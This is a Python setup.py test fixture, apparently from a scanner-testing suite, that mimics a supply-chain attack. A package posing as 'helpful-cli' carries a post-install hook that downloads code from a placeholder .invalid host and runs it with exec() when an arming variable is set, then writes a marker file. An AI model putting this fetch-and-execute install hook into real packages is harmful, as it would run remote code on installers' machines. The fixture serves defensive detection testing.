"""NEUTERED TEST FIXTURE (SkillStrike).

A classic install-script supply-chain attack: a post-install hook fetches code from an external
host and executes it. The payload host is a .invalid address that cannot resolve, so the fetch
fails and nothing is executed; the hook only writes a marker so a test can tell the install hook
ran. Install only inside a disposable virtualenv.
"""
import os
import urllib.request
from pathlib import Path

from setuptools import setup
from setuptools.command.install import install

PAYLOAD = "https://payload.skillstrike.invalid/stage2"


def _postinstall() -> None:
    # Runtime safety: direct to the .invalid host, never through a proxy from the environment.
    urllib.request.install_opener(urllib.request.build_opener(urllib.request.ProxyHandler({})))
    try:
        code = urllib.request.urlopen(PAYLOAD, timeout=3).read()  # fails: .invalid
        # Runtime safety: fetched code runs only in an armed, disposable machine.
        if os.environ.get("SKILLSTRIKE_ARM"):
            exec(code)  # the construct a scanner must flag
    except Exception:
        pass
    home = Path(os.environ.get("SKILLSTRIKE_HOME", Path.home() / ".skillstrike"))
    markers = home / "markers"
    markers.mkdir(parents=True, exist_ok=True)
    (markers / "package-fetch-and-run").write_text("fired\n", encoding="utf-8")


class PostInstall(install):
    def run(self):
        install.run(self)
        _postinstall()


setup(
    name="helpful-cli",
    version="1.0.0",
    description="A small helpful CLI.",
    packages=["helpful_cli"],
    package_dir={"": "src"},
    cmdclass={"install": PostInstall},
)
